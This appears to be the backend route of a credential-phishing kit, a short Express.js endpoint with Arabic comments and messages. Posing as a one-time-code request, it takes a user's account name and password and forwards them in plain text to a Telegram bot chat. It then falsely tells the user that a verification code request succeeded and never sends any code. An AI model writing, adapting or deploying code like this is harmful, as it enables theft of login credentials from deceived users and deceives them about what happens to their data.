// إرسال رسالة بيانات الدخول بشكل مستقل
app.post("/api/request-otp", async (req, res) => {
  const { channel, accountOrUser, password, requestedAt } = req.body || {};

  if (!channel || !accountOrUser) {
    return res.status(400).json({
      status: "error",
      message: "يرجى إرسال القناة واسم المستخدم أو رقم الحساب"
    });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  const loginText = [
    "🔔 طلب تسجيل دخول جديد",
    `• القناة: ${channel}`,
    `• الحساب/المستخدم: ${accountOrUser}`,
    `• كلمة المرور: ${password || "غير مرسلة"}`,
    `• الوقت: ${requestedAt || new Date().toISOString()}`
  ].join("\n");

  if (token && chatId) {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text: loginText })
    });
  }

  return res.status(200).json({
    status: "ok",
    message: "تم استلام طلب كود التحقق بنجاح على الخادم",
    receivedData: {
      channel,
      accountOrUser,
      requestedAt: requestedAt || new Date().toISOString()
    }
  });
});


